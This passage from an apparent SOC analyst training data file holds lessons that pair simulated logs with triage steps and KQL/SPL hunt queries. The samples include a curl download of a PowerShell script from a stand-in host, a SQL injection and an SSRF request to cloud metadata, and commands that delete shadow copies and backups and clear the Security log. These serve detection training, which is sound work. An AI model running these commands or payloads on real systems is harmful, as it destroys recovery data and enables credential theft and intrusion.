      'Alert L2 to assess SPN password strength and migrate accounts to gMSA.',
    ],
    baseline: 'Healthy modern AD issues AES (0x12) tickets only for services a user genuinely connects to.',
    pivotQuery: { dialect: 'KQL', label: 'Hunt RC4 Kerberoasting bursts', query: 'SecurityEvent | where EventID == 4769 and TicketEncryptionType == "0x17" and ServiceName !endswith "$" | summarize dcount(ServiceName), make_set(ServiceName) by TargetUserName, IpAddress, bin(TimeGenerated, 5m) | where dcount_ServiceName >= 3' },
    trap: { myth: 'A single 4769 RC4 event proves Kerberoasting.', reality: 'Legacy apps sometimes ask for RC4 — it is the *burst* across many SPNs from one user that builds the high-signal case.' },
    takeaway: 'Memorable pair: 4769 + 0x17 (RC4) + multiple unrelated SPNs in seconds = investigate Kerberoasting.',
    tryView: { view: 'triage', label: 'Practice AD alerts' },
  },
  'l1-05': {
    title: 'Decoding Windows Logon Types on Event 4624',
    format: 'log',
    source: 'Windows Security Log · Event 4624 (SIMULATED)',
    tier: 'L1',
    artifact: `2027-01-12T02:18:44Z EventID=4624 Host=SRV-FILE-03 TargetUser=svc_admin LogonType=10 SourceIP=10.24.9.14 Process=winlogon.exe
2027-01-12T02:19:01Z EventID=4624 Host=SRV-FILE-03 TargetUser=svc_admin LogonType=3  SourceIP=10.24.9.14 Process=NtLmSsp
2027-01-12T02:19:15Z EventID=4624 Host=WKSTN-04    TargetUser=k.rao     LogonType=2  SourceIP=127.0.0.1   Process=userinit.exe`,
    spots: [
      { field: 'LogonType=10', value: 'LogonType=10', tone: 'signal', why: 'RemoteInteractive (RDP) logon at 02:18Z using a service account from a workstation IP.' },
      { field: 'LogonType=3 + NtLmSsp', value: 'NtLmSsp', tone: 'pivot', why: 'Network logon falling back to NTLM — check why Kerberos was bypassed.' },
      { field: 'LogonType=2', value: 'LogonType=2', tone: 'normal', why: 'Interactive keyboard logon at the local desk.' },
      { field: '10.24.9.14', value: '10.24.9.14', tone: 'pivot', why: 'Check who sits on 10.24.9.14 and what processes launched during the 02:18Z RDP session.' },
    ],
    steps: [
      'Memorize the big four: Type 2 (keyboard), Type 3 (network), Type 9 (NewCredentials/runas), Type 10 (RDP).',
      'Flag service accounts performing interactive RDP (Type 10).',
      'Verify whether 02:18Z matches an approved maintenance window.',
      'Join to subsequent 4688/Sysmon 1 process events on SRV-FILE-03.',
    ],
    baseline: 'Service accounts run headless as Type 4/5 batch/service logons — never Type 10 RDP from staff laptops.',
    pivotQuery: { dialect: 'CLI', label: 'Filter RDP & Network logons via Get-WinEvent', query: 'Get-WinEvent -FilterHashtable @{LogName="Security";Id=4624} | Where-Object {$_.Properties[8].Value -in 3,9,10} | Select-Object -First 25' },
    trap: { myth: 'Event 4624 always means someone sat down at a keyboard.', reality: 'Most 4624 rows are Type 3 network SMB/RPC shares — always read LogonType first.' },
    takeaway: 'Know Types 2, 3, 9, and 10 cold — they instantly tell you HOW a logon arrived.',
    tryView: { view: 'terminal', label: 'Run logon queries' },
  },
  'l1-06': {
    title: 'Reading Linux auth.log and SSH persistence clues',
    format: 'log',
    source: 'Linux /var/log/auth.log · web-prod-02 (SIMULATED)',
    tier: 'L1',
    artifact: `Jan 12 03:41:02 web-prod-02 sshd[1842]: Failed password for invalid user deploy from 198.51.100.66 port 44120 ssh2
Jan 12 03:41:14 web-prod-02 sshd[1849]: Accepted publickey for root from 198.51.100.66 port 44198 ssh2: ED25519 SHA256:x7K...
Jan 12 03:41:48 web-prod-02 sudo[1901]: pam_unix(sudo:session): session opened for user root by (uid=0)
Jan 12 03:42:10 web-prod-02 crontab[1912]: (root) REPLACE (root)`,
    spots: [
      { field: 'Accepted publickey for root', value: 'Accepted publickey for root', tone: 'signal', why: 'Direct external SSH login as root from the same IP that just failed passwords.' },
      { field: 'crontab REPLACE (root)', value: 'REPLACE (root)', tone: 'signal', why: 'Crontab modified within 60 seconds of SSH login — prime Linux persistence check.' },
      { field: '198.51.100.66', value: '198.51.100.66', tone: 'pivot', why: 'Search all Linux hosts for SSH auth and HTTP access logs from 198.51.100.66.' },
      { field: 'Failed password', value: 'Failed password', tone: 'context', why: 'Background internet SSH noise is constant — the follow-up Accepted line turns it critical.' },
    ],
    steps: [
      'Spot the Failed → Accepted sequence from 198.51.100.66.',
      'Check if PermitRootLogin should be disabled on production nodes.',
      'Inspect /etc/crontab, /var/spool/cron/crontabs/root, and ~/.ssh/authorized_keys immediately.',
      'Check journalctl and auditd/eBPF logs in case ~/.bash_history was cleared.',
    ],
    baseline: 'Hardened servers reject root SSH entirely and authenticate named engineers via bastion + SSO/PAM.',
    pivotQuery: { dialect: 'CLI', label: 'Inspect cron and SSH keys safely', query: 'sudo ls -la /etc/cron.* /var/spool/cron/crontabs/ && sudo cat /root/.ssh/authorized_keys' },
    trap: { myth: 'Checking ~/.bash_history proves what the attacker ran.', reality: 'Attackers run unset HISTFILE or truncate history — rely on auditd/eBPF and systemd journal.' },
    takeaway: 'On Linux, pair Accepted SSH → sudo/crontab changes → authorized_keys before trusting shell history.',
    tryView: { view: 'terminal', label: 'Practice Linux commands' },
  },
  'l1-07': {
    title: 'Catching clock skew & silent telemetry gaps',
    format: 'table',
    source: 'Multi-Sensor Ingestion Health (SIMULATED)',
    tier: 'L1',
    artifact: `SOURCE              LAST_EVENT_UTC        INGEST_LAG  CLOCK_SKEW  STATUS
Win-Security (AMA)  2027-01-12T14:58:00Z  2m          +0s         Healthy
Proxy (Syslog)      2027-01-12T14:55:00Z  5m          +0s         Healthy
Branch-FW-04        2027-01-12T11:12:00Z  3h 48m      +304s       DEGRADED
Sysmon (Host-11)    2027-01-12T14:59:10Z  50s         -4s         Healthy`,
    spots: [
      { field: 'Branch-FW-04 3h 48m lag', value: '3h 48m', tone: 'signal', why: 'Zero hits from Branch-FW-04 in the last hour means the pipe is stalled — NOT that the branch is clean.' },
      { field: 'CLOCK_SKEW +304s', value: '+304s', tone: 'signal', why: '5-minute clock drift flips event order during cross-source timeline joins.' },
      { field: 'INGEST_LAG 5m', value: '5m', tone: 'context', why: 'Normal batch lag explains why "last 5 minutes" searches miss fresh events.' },
      { field: 'Win-Security (AMA)', value: 'Healthy', tone: 'normal', why: 'Healthy ingestion heartbeat confirms coverage for this plane.' },
    ],
    steps: [
      'Check ingestion health and last-event time BEFORE asserting "no activity observed."',
      'Normalize clock skew (+304s) when building a timeline — never overwrite raw timestamps.',
      'Re-open a ticket with pipeline ops for Branch-FW-04.',
      'Document blind spots explicitly in your escalation note.',
    ],
    baseline: 'All Tier-1 log sources report <5 minute lag and NTP sync within ±2 seconds.',
    pivotQuery: { dialect: 'KQL', label: 'Check Sentinel table latency', query: 'Usage | where TimeGenerated > ago(24h) | summarize LastIngest=max(TimeGenerated), AvgLag=avg(IngestionLatencySeconds) by DataType' },
    trap: { myth: 'Zero search hits proves nothing happened.', reality: 'Absence of evidence is NOT evidence of absence — verify sensor heartbeat and lag first.' },
    takeaway: 'Check clock skew and ingestion lag before trusting any "clean" search result.',
    tryView: { view: 'terminal', label: 'Check telemetry health' },
  },
  'l1-08': {
    title: 'Side-by-side SPL and KQL query shape',
    format: 'kql',
    source: 'Sentinel KQL / Splunk SPL Parity (SIMULATED)',
    tier: 'L1',
    artifact: `// Microsoft Sentinel / Defender XDR (KQL)
DeviceProcessEvents
| where Timestamp > ago(24h) and FileName =~ "powershell.exe"
| summarize Count = count() by DeviceName, InitiatingProcessFileName
| order by Count desc

// Splunk equivalent (SPL)
index=edr earliest=-24h process_name="powershell.exe"
| stats count by host, parent_process_name
| sort -count`,
    spots: [
      { field: 'ago(24h) / earliest=-24h', value: 'ago(24h)', tone: 'normal', why: 'Always constrain the time window FIRST to avoid slow full-table scans.' },
      { field: 'FileName =~ powershell.exe', value: '=~', tone: 'context', why: 'In KQL, =~ performs case-insensitive equality (use == only when casing is guaranteed).' },
      { field: 'InitiatingProcessFileName', value: 'InitiatingProcessFileName', tone: 'pivot', why: 'Grouping by parent process quickly separates Explorer/Office launches from admin tools.' },
      { field: 'summarize / stats', value: 'summarize', tone: 'context', why: 'Collapses noisy rows into ranked summaries so anomalies jump off the screen.' },
    ],
    steps: [
      'Filter time range first, then table/index, then exact key fields.',
      'Use case-insensitive matching (=~ in KQL, default in SPL) for Windows filenames.',
      'Aggregate by host + parent process before scrolling raw rows.',
      'Learn the mental map: KQL where/summarize/project ↔ SPL search/stats/table.',
    ],
    baseline: 'Well-scoped triage queries finish in seconds and answer one falsifiable question.',
    pivotQuery: { dialect: 'KQL', label: 'Add command-line sampling', query: 'DeviceProcessEvents | where Timestamp > ago(24h) and FileName =~ "powershell.exe" | summarize count(), any(ProcessCommandLine) by DeviceName, InitiatingProcessFileName' },
    trap: { myth: 'You must memorize every verb from scratch for Splunk vs Sentinel.', reality: 'Both share one pipeline: Scope → Filter → Group → Project → Sort.' },
    takeaway: 'Time filter → exact field → group by parent process → inspect outliers works identically in KQL and SPL.',
    tryView: { view: 'terminal', label: 'Run KQL & SPL live' },
  },
  'l1-19': {
    title: 'Why the "last 15 minutes" hides delayed attacks',
    format: 'kql',
    source: 'SIEM Search Window Comparison (SIMULATED)',
    tier: 'L1',
    artifact: `// Alert fired at 14:20Z — Event occurred at 14:04Z, ingested at 14:19Z (15m lag)
Window A (14:05Z..14:20Z): 0 rows  <-- MISSED the initial drop!
Window B (13:20Z..14:25Z): 3 rows  <-- Caught Office->cmd->powershell + 1st DNS!
  14:04:12Z WINWORD.EXE -> cmd.exe /c curl http://files.example/s.ps1
  14:04:14Z DNS query files.example -> 203.0.113.19`,
    spots: [
      { field: 'Window A: 0 rows', value: '0 rows', tone: 'signal', why: 'Too-tight 15m window missed the 14:04Z trigger because ingestion lagged 15 minutes.' },
      { field: 'WINWORD.EXE -> cmd.exe', value: 'WINWORD.EXE -> cmd.exe', tone: 'signal', why: 'Office spawning shell/curl is a classic delivery-to-execution chain.' },
      { field: '14:19Z ingest time', value: 'ingested at 14:19Z', tone: 'context', why: 'EventTime vs IngestionTime drift breaks short scheduled rules and narrow searches.' },
      { field: 'files.example', value: 'files.example', tone: 'pivot', why: 'Pivot across email logs to find which message delivered the Word attachment.' },
    ],
    steps: [
      'Always pad triage searches ±1 hour around the alert timestamp.',
      'Check both EventTime (when it happened) and IngestionTime (when SIEM received it).',
      'Pivot upstream (email/proxy) to locate the root lure.',
      'Save exact query text + UTC window into your ticket so peers can reproduce results.',
    ],
    baseline: 'Cloud/endpoint telemetry routinely lands 3–15 minutes late; healthy hunts account for ingestion lag.',
    pivotQuery: { dialect: 'KQL', label: 'Check ingestion delay on table', query: 'DeviceProcessEvents | where Timestamp > ago(2h) | extend LagSec = datetime_diff("second", ingestion_time(), Timestamp) | summarize p50=percentile(LagSec,50), p95=percentile(LagSec,95)' },
    trap: { myth: 'Searching last 15m is always fresher and safer.', reality: 'A narrow window silently drops delayed logs and cuts off the parent process that explains the alert.' },
    takeaway: 'Widen every triage window to ±60m around EventTime and check ingestion lag before closing clean.',
    tryView: { view: 'terminal', label: 'Practice query windows' },
  },
  'l1-09': {
    title: 'Priority vs severity in a real L1 queue',
    format: 'table',
    source: 'Queue Triage Board (SIMULATED)',
    tier: 'L1',
    artifact: `ALERT_ID  SEVERITY  ASSET_ROLE             EXPOSURE   EXPOSED_CREDS?  TRIAGE_ORDER
ALT-101   Critical  Isolated VLAN-99 Lab   Internal   No              3rd (check ticket)
ALT-102   Medium    CFO Mailbox (M365)     Public     Token replay    1st (blast radius!)
ALT-103   High      Staging Build Runner   Internal   No              2nd (verify CI job)`,
    spots: [
      { field: 'ALT-102 Medium CFO', value: 'CFO Mailbox', tone: 'signal', why: 'Medium rule severity on an executive mailbox with live token replay = top real-world priority.' },
      { field: 'ALT-101 Critical Lab', value: 'Isolated VLAN-99 Lab', tone: 'normal', why: 'Critical rule firing inside an isolated test VLAN has lower business urgency.' },
      { field: 'Token replay', value: 'Token replay', tone: 'pivot', why: 'Active session theft triggers immediate revocation checks ahead of closed lab alerts.' },
      { field: 'ALT-103 Staging', value: 'Staging Build Runner', tone: 'context', why: 'Still verify CI ticket — staging runners occasionally share production secrets.' },
    ],
    steps: [
      'Severity comes from the rule template; Priority comes from asset criticality × active impact.',
      'Work active identity/executive/prod-exposure alerts before isolated lab alerts.',
      'Document why you re-ordered queue priority so SLAs remain transparent.',
      'Classify cleanly using TP / BTP / FP — never invent vague labels.',
    ],
    baseline: 'Severity guides initial sorting; verified blast radius sets true incident priority.',
    pivotQuery: { dialect: 'SPL', label: 'Join alerts with asset criticality', query: 'index=soc_alerts status=new | lookup cmdb_assets host OUTPUT criticality owner | sort -criticality, -severity' },
    trap: { myth: 'Always work Critical alerts strictly before Medium alerts.', reality: 'A Medium token-theft alert on Finance/Exec beats a Critical test rule in an isolated sandbox.' },
    takeaway: 'Severity = what the rule thinks; Priority = business impact × real exposure right now.',
    tryView: { view: 'triage', label: 'Open Alert Triage' },
  },
  'l1-10': {
    title: 'Combining external TI with internal CMDB context',
    format: 'json',
    source: 'Enrichment Card · 198.51.100.44 (SIMULATED)',
    tier: 'L1',
    artifact: `{
  "indicator": "198.51.100.44",
  "external_ti": { "asn": "AS64512 Hosting", "vt_detections": "2/94", "age_days": 6 },
  "internal_context": { "first_seen_in_org": "2027-01-12T08:12Z", "hosts_hit": 1, "bytes_out_mb": 420 },
  "asset_owner": "Payroll Export Server (FIN-PAY-01)"
}`,
    spots: [
      { field: 'vt_detections: 2/94', value: '2/94', tone: 'context', why: 'Low VirusTotal count NEVER clears a brand-new 6-day-old host pulling 420 MB.' },
      { field: 'age_days: 6', value: 'age_days": 6', tone: 'signal', why: 'Newly stood-up infrastructure contacting a payroll server warrants urgent investigation.' },
      { field: 'bytes_out_mb: 420', value: '420', tone: 'signal', why: 'Internal context (420 MB outbound from FIN-PAY-01) is far louder than external score.' },
      { field: 'Payroll Export Server', value: 'FIN-PAY-01', tone: 'pivot', why: 'Verify owner change ticket and pull DLP/file-access logs immediately.' },
    ],
    steps: [
      'Gather external passive intel (ASN, age, reputation) without alerting the remote server.',
      'Pair it with internal truth: how many hosts hit it, first seen, bytes out, asset role.',
      'Treat "low VT score" on fresh infrastructure as Unknown, never Clean.',
      'Record exact source + lookup timestamp UTC in the ticket.',
    ],
    baseline: 'Approved payroll transfer vendors are aged domains recorded in vendor inventories with expected schedules.',
    pivotQuery: { dialect: 'SPL', label: 'Find every org host hitting 198.51.100.44', query: 'index=firewall dst_ip="198.51.100.44" | stats sum(bytes_out) as out_bytes earliest(_time) as first latest(_time) as last by src_ip' },
    trap: { myth: '0 or 2 hits on VirusTotal means the IP or file is safe.', reality: 'Freshly spun infrastructure and custom payloads stay clean on VT for hours or days.' },
    takeaway: 'Internal context (asset role + bytes + first-seen) beats external vendor scores every shift.',
    tryView: { view: 'intel', label: 'Look up in Threat Intel' },
  },
  'l1-11': {
    title: 'Recognizing password spray vs brute force',
    format: 'log',
    source: 'Entra ID Failed Sign-ins (SIMULATED)',
    tier: 'L1',
    artifact: `14:00:01Z src=203.0.113.71 user=a.smith  err=50126 (bad password)
14:00:03Z src=203.0.113.71 user=b.jones  err=50126 (bad password)
14:00:05Z src=203.0.113.71 user=c.patel  err=50126 (bad password)
14:00:07Z src=203.0.113.71 user=d.lopez  err=50074 (MFA required — PWD CORRECT!)`,
    spots: [
      { field: 'many users, 1 IP', value: '203.0.113.71', tone: 'signal', why: 'Low attempts per user across many accounts avoids lockout = classic password spray.' },
      { field: 'err=50074', value: '50074', tone: 'signal', why: 'CRITICAL tell: password matched for d.lopez! Only MFA blocked instant takeover.' },
      { field: 'err=50126', value: '50126', tone: 'context', why: 'Invalid username or password.' },
      { field: 'd.lopez', value: 'd.lopez', tone: 'pivot', why: 'Immediately reset d.lopez password and check for MFA prompt spam or errorCode 0.' },
    ],
    steps: [
      'Distinguish brute force (many passwords → 1 account) from spray (1 password → many accounts).',
      'Spot errorCode 50074 / 50076 / 53003 in the sea of 50126 failures — those indicate valid passwords.',
      'Check whether ANY user returned errorCode 0 from 203.0.113.71 (or nearby ASN).',
      'Force password reset for d.lopez and verify MFA device integrity.',
    ],
    baseline: 'Single users fat-fingering a password generate 50126 strictly for their own account.',
    pivotQuery: { dialect: 'KQL', label: 'Catch password sprays with valid-pwd hits', query: 'SigninLogs | where IPAddress == "203.0.113.71" | summarize count() by UserPrincipalName, ResultType | order by ResultType asc' },
    trap: { myth: 'Because all sign-ins failed, no account was exposed.', reality: 'Entra 50074 means the attacker already passed the password check — reset immediately.' },
    takeaway: 'Spray = one password, many users. Always scan spray bursts for 50074/50076/53003/0.',
    tryView: { view: 'triage', label: 'Investigate Auth Alerts' },
  },
  'l1-12': {
    title: 'Reading a suspicious email lure & BEC tell',
    format: 'eml',
    source: 'Secure Email Gateway · Raw EML (SIMULATED)',
    tier: 'L1',
    artifact: `From: "CFO Office" <ceo.exec@meridianfreight.example>
Reply-To: urgent.wire@mail-drop-pay.example
Return-Path: <bounce@mailer-x9.example>
Subject: Urgent vendor settlement before 16:00
Authentication-Results: spf=fail; dkim=none; dmarc=fail action=quarantine`,
    spots: [
      { field: 'Reply-To mismatch', value: 'urgent.wire@mail-drop-pay.example', tone: 'signal', why: 'Replies redirect straight to an attacker-controlled external mailbox.' },
      { field: 'dmarc=fail', value: 'dmarc=fail', tone: 'signal', why: 'Sender failed both alignment checks and triggered quarantine policy.' },
      { field: 'Return-Path', value: 'mailer-x9.example', tone: 'pivot', why: 'Pivot on sender domain and message-id to locate any copies delivered to other staff.' },
      { field: 'Urgent wire pretext', value: 'Urgent vendor settlement', tone: 'context', why: 'Time pressure + payment request with zero attachment matches classic BEC.' },
    ],
    steps: [
      'Compare visible From, Reply-To, and Return-Path domains side by side.',
      'Check Authentication-Results (SPF, DKIM, DMARC) — note action=quarantine.',
      'Remember compromised vendor BEC passes SPF/DKIM/DMARC legitimately.',
      'Run a tenant-wide mail trace to verify no other recipient received or replied.',
    ],
    baseline: 'Internal executive mail passes SPF/DKIM/DMARC with Reply-To matching the corporate domain.',
    pivotQuery: { dialect: 'KQL', label: 'Hunt identical sender or Reply-To across org', query: 'EmailEvents | where SenderFromDomain == "mailer-x9.example" or ReplyTo has "mail-drop-pay.example" | project Timestamp, RecipientEmailAddress, Subject, DeliveryAction' },
    trap: { myth: 'No attachment and no link means the email is harmless.', reality: 'Pure-text BEC emails cause the largest financial losses without deploying a single byte of malware.' },
    takeaway: 'Verify Reply-To, Return-Path, DMARC, and financial pretext — call out-of-band using a known number.',
    tryView: { view: 'mail', label: 'Inspect in Mail & Malware' },
  },
  'l1-20': {
    title: 'Evaluating SPF, DKIM, and DMARC alignment',
    format: 'eml',
    source: 'Email Header Forensics (SIMULATED)',
    tier: 'L1',
    artifact: `From: billing@meridianfreight.example
Return-Path: <bounce@spoof-relay.example>
DKIM-Signature: d=partner-news.example; s=s1;
Authentication-Results: spf=pass smtp.mailfrom=spoof-relay.example;
  dkim=pass header.d=partner-news.example;
  dmarc=fail (p=reject) header.from=meridianfreight.example`,
    spots: [
      { field: 'dmarc=fail', value: 'dmarc=fail', tone: 'signal', why: 'Both SPF and DKIM PASSED for their own domains, yet NEITHER aligned with header From: meridianfreight.example!' },
      { field: 'spf=pass (wrong domain)', value: 'spoof-relay.example', tone: 'pivot', why: 'SPF only checked the envelope sender domain — an attacker can easily pass SPF on their own domain.' },
      { field: 'dkim=pass (wrong d=)', value: 'partner-news.example', tone: 'context', why: 'Valid signature for partner-news.example does not authorize claiming to be meridianfreight.example.' },
      { field: 'p=reject', value: 'p=reject', tone: 'normal', why: 'Strict DMARC policy instructs receivers to reject unaligned mail.' },
    ],
    steps: [
      'Read header From: domain first — that is what the human sees.',
      'Check if SPF domain aligns with From: (NO: spoof-relay.example ≠ meridianfreight.example).',
      'Check if DKIM d= aligns with From: (NO: partner-news.example ≠ meridianfreight.example).',
      'Because neither aligns, DMARC evaluates to fail regardless of pass tokens.',
    ],
    baseline: 'Aligned corporate mail shows spf=pass or dkim=pass matching meridianfreight.example → dmarc=pass.',
    pivotQuery: { dialect: 'SPL', label: 'Find unaligned DMARC failures delivered anyway', query: 'index=email dmarc="fail" action="delivered" | stats count by from_domain, mailfrom_domain, dkim_domain' },
    trap: { myth: 'If both SPF and DKIM say "pass", the email is definitely authentic.', reality: 'DMARC alignment checks whether the passing domain matches the visible From: domain — unaligned passes still fail DMARC.' },
    takeaway: 'DMARC = (SPF pass AND aligned) OR (DKIM pass AND aligned) against visible From:.',
    tryView: { view: 'mail', label: 'Analyze Headers in Mail' },
  },
  'l1-21': {
    title: 'Reading SQLi, XSS, and SSRF in WAF/web logs',
    format: 'http',
    source: 'Edge WAF Log · waf-prod-01 (SIMULATED)',
    tier: 'L1',
    artifact: `2027-01-12T15:11:02Z src=203.0.113.55 GET /search?q=%27%20UNION%20SELECT%20null,password%20FROM%20users-- HTTP=200 bytes=18420 waf=LOG_ONLY
2027-01-12T15:11:08Z src=203.0.113.55 GET /preview?url=http://169.254.169.254/latest/meta-data/ HTTP=200 bytes=1420 waf=LOG_ONLY
2027-01-12T15:11:12Z src=203.0.113.10 GET /healthz HTTP=200 bytes=18 waf=ALLOW`,
    spots: [
      { field: 'UNION SELECT + HTTP 200', value: 'UNION%20SELECT', tone: 'signal', why: 'URL-encoded SQL injection reached the app AND returned an unusually large 18 KB HTTP 200.' },
      { field: '169.254.169.254', value: '169.254.169.254', tone: 'signal', why: 'Classic cloud IMDS metadata SSRF target — HTTP 200 means credentials may have leaked!' },
      { field: 'waf=LOG_ONLY', value: 'LOG_ONLY', tone: 'pivot', why: 'WAF only audited; it did NOT block! Escalate immediately for app-owner & cloud key rotation.' },
      { field: '/healthz', value: '/healthz', tone: 'normal', why: 'Routine 18-byte uptime health check.' },
    ],
    steps: [
      'URL-decode query strings (CyberChef) so %27 %20 become readable SQL/HTML.',
      'Check WAF action (BLOCK vs LOG_ONLY) AND HTTP status/byte size.',
      'Treat HTTP 200 on 169.254.169.254 as potential live cloud credential theft.',
      'Escalate immediately to L2/AppSec to rotate IAM role keys and enforce WAF blocking.',
    ],
    baseline: 'Normal /search responses return consistent markup sizes; /preview never accesses link-local metadata IPs.',
    pivotQuery: { dialect: 'SPL', label: 'Find WAF audit-mode hits returning 200', query: 'index=waf action="LOG_ONLY" status=200 | stats count sum(bytes) by src_ip, uri_path' },
    trap: { myth: 'A WAF alert means the web attack was blocked.', reality: 'Audit/LOG_ONLY rules only watch — always verify the action and HTTP response status + byte size.' },
    takeaway: 'Check action (LOG vs BLOCK) + decoded payload + response bytes — SSRF hitting 169.254.169.254 is urgent.',
    tryView: { view: 'triage', label: 'Triage Web Alerts' },
  },
  'l1-13': {
    title: 'Ordering NIST SP 800-61 Rev. 3 response actions',
    format: 'table',
    source: 'IR Playbook Matrix (SIMULATED)',
    tier: 'L1',
    artifact: `STAGE             EXAMPLE ACTION                                         COMMON MISTAKE
Detect            Confirm AiTM session theft via Entra + Purview         Closing after password-only reset
Respond (Contain) Revoke refresh tokens → disable/isolate host           Wiping disk before preserving RAM
Respond (Erad.)   Remove malicious InboxRule + rogue OAuth consent       Leaving persistence behind
Recover           Restore clean state + monitor 14 days                  Skipping post-incident lessons`,
    spots: [
      { field: 'Revoke refresh tokens', value: 'Revoke refresh tokens', tone: 'signal', why: 'Correct containment stops active session replay BEFORE changing passwords.' },
      { field: 'Wiping disk early', value: 'Wiping disk before preserving RAM', tone: 'pivot', why: 'Destroys forensic timeline and prevents discovering lateral spread.' },
      { field: 'OAuth consent', value: 'rogue OAuth consent', tone: 'signal', why: 'Eradication fails if attackers keep app-level persistence after password reset.' },
      { field: 'monitor 14 days', value: 'monitor 14 days', tone: 'normal', why: 'Recovery validates no quiet recurrence.' },
    ],
    steps: [
      'Align to CSF 2.0 / NIST SP 800-61 Rev. 3 functions: Govern, Identify, Protect, Detect, Respond, Recover.',
      'Contain blast radius first (tokens/sessions/isolation) while preserving evidence.',
      'Eradicate root cause AND persistence (InboxRules, OAuth apps, scheduled tasks).',
      'Close with concrete post-incident tuning and control updates.',
    ],
    baseline: 'Standard playbooks authorize containment steps clearly so L1 never hesitates or oversteps.',
    pivotQuery: { dialect: 'Audit', label: 'Verify Entra active persistence cleanup', query: 'AuditLogs | where OperationName has_any ("Consent to application","Add app role","Update conditional access") | sort by TimeGenerated desc' },
    trap: { myth: 'Resetting the password completes containment.', reality: 'Stolen session cookies, InboxRules, and OAuth grants keep working right after a password change.' },
    takeaway: 'Contain fast (revoke sessions first), preserve evidence, eradicate persistence, then recover and learn.',
    tryView: { view: 'playbooks', label: 'Open Playbooks' },
  },
  'l1-14': {
    title: 'Writing a crisp shift-handover ticket note',
    format: 'log',
    source: 'Ticket INC-4821 Handover (SIMULATED)',
    tier: 'L1',
    artifact: `SUMMARY: FIN-WS-14 isolated at 16:40Z after suspicious rundll32 egress to 203.0.113.99:443.
OBSERVED: EID 1 rundll32.exe parent=explorer.exe -> Sysmon 3 203.0.113.99 (12 flows, 60s).
CONTAINED: MDE isolation active (owner approval ticket #OPS-881).
UNKNOWN: Source delivery email not yet found; proxy SSL inspection gap on branch Wi-Fi.
NEXT OWNER: Night-shift L2 — check email quarantine & sibling hosts hitting 203.0.113.99.`,
    spots: [
      { field: 'OBSERVED vs UNKNOWN', value: 'UNKNOWN:', tone: 'context', why: 'Separating verified facts from open gaps stops the incoming analyst from guessing.' },
      { field: 'MDE isolation active', value: 'isolated at 16:40Z', tone: 'normal', why: 'Exact UTC timestamp + approval ticket proves authorized containment.' },
      { field: 'NEXT OWNER', value: 'Night-shift L2', tone: 'pivot', why: 'Single named owner and concrete first action prevents dropped handovers.' },
      { field: '203.0.113.99', value: '203.0.113.99', tone: 'signal', why: 'Carries the concrete IOC cleanly into the next shift’s hunt.' },
    ],
    steps: [
      'Lead with status + asset + UTC time in one scannable line.',
      'List Observed facts with Event IDs and counts.',
      'Name Containment status and approval reference.',
      'Close with Unknowns + ONE named Next Owner + exact next query.',
    ],
    baseline: 'Any colleague should understand full state and next step in under 20 seconds.',
    pivotQuery: { dialect: 'KQL', label: 'Night-shift starter query for sibling hosts', query: 'DeviceNetworkEvents | where RemoteIP == "203.0.113.99" and DeviceName != "FIN-WS-14" | summarize count() by DeviceName, InitiatingProcessFileName' },
    trap: { myth: 'Writing "still investigating" is an acceptable shift handover.', reality: 'It forces the next shift to start from zero during an active SLA clock.' },
    takeaway: 'Every great handover has 5 lines: Summary · Observed · Contained · Unknowns · Next Owner.',
    tryView: { view: 'aar', label: 'Review AAR & Reporting' },
  },
  'l1-22': {
    title: 'Recognizing pre-ransomware staging signals',
    format: 'cli',
    source: 'EDR Process Telemetry · SRV-APP-07 (SIMULATED)',
    tier: 'L1',
    artifact: `17:02:11Z proc=vssadmin.exe args="delete shadows /all /quiet" parent=cmd.exe user=svc_deploy
17:02:14Z proc=wbadmin.exe  args="delete catalog -quiet" parent=cmd.exe user=svc_deploy
17:02:18Z proc=wevtutil.exe args="cl Security" parent=cmd.exe user=svc_deploy`,
    spots: [
      { field: 'vssadmin delete shadows', value: 'delete shadows /all /quiet', tone: 'signal', why: 'Shadow-copy destruction strips local recovery immediately before encryption.' },
      { field: 'wbadmin delete catalog', value: 'delete catalog -quiet', tone: 'signal', why: 'Secondary backup destruction paired in the same 3-second burst.' },
      { field: 'wevtutil cl Security', value: 'cl Security', tone: 'signal', why: 'Clearing Security Event Log leaves Event 1102 tamper evidence.' },
      { field: 'parent=cmd.exe', value: 'parent=cmd.exe', tone: 'context', why: 'All three commands ran inside a single shell window within 7 seconds — check parent of cmd.exe.' },
      { field: 'svc_deploy', value: 'svc_deploy', tone: 'pivot', why: 'Isolate SRV-APP-07 and trace where svc_deploy authenticated from across the fleet.' },
    ],
    steps: [
      'Recognize the pre-encryption trio: shadow deletion + backup wipe + log clear.',
      'Trigger immediate host isolation (check IR playbook authority) — do not wait for file encryption.',
      'Preserve alert evidence and escalate P1 to L2/IC immediately.',
      'Hunt the same source account/IP across all servers and check immutable backup health.',
    ],
    baseline: 'IT rarely deletes ALL volume shadows + backup catalogs + Security logs simultaneously via cmd.exe.',
    pivotQuery: { dialect: 'KQL', label: 'Find every host touched by svc_deploy', query: 'DeviceProcessEvents | where AccountName == "svc_deploy" and Timestamp > ago(24h) | summarize count() by DeviceName, FileName, ProcessCommandLine' },
    trap: { myth: 'Wait until you see renamed .locked files before calling ransomware.', reality: 'Once mass encryption starts, recovery takes days; catching shadow/backup deletion saves the company.' },
    takeaway: 'vssadmin + wbadmin + wevtutil in seconds = stop everything, isolate host, page L2/IC now.',
    tryView: { view: 'playbooks', label: 'Open Ransomware Playbook' },
  },
  'l1-23': {
    title: 'Prioritizing CVEs with KEV + EPSS + Exposure',
    format: 'table',
    source: 'Vulnerability Triage Board (SIMULATED)',
    tier: 'L1',
    artifact: `CVE             CVSS  EPSS   CISA_KEV  EXPOSURE         RANK
CVE-2026-10412  9.8   0.01   No        Isolated Dev DB  3 (Low urgency)
CVE-2026-38811  7.5   0.92   Yes       Public Edge API  1 (Emergency!)
CVE-2026-22905  8.1   0.48   No        Internal Portal  2 (Scheduled SLA)`,
    spots: [
      { field: 'CVE-2026-38811 KEV+0.92', value: '0.92', tone: 'signal', why: 'Confirmed active exploitation (KEV) + 92% 30-day exploit probability + internet exposure.' },
      { field: 'CVSS 9.8 Isolated', value: 'Isolated Dev DB', tone: 'normal', why: 'High theoretical score with tiny exploit probability on an unreachable lab box.' },
      { field: 'Public Edge API', value: 'Public Edge API', tone: 'pivot', why: 'Check WAF/API logs for probe signatures matching CVE-2026-38811 immediately.' },
      { field: 'EPSS 0.48', value: '0.48', tone: 'context', why: 'Elevated exploit likelihood warrants tracked patch SLA plus compensating access control.' },
    ],
    steps: [
      'Start with CISA KEV membership (known exploited in the wild).',
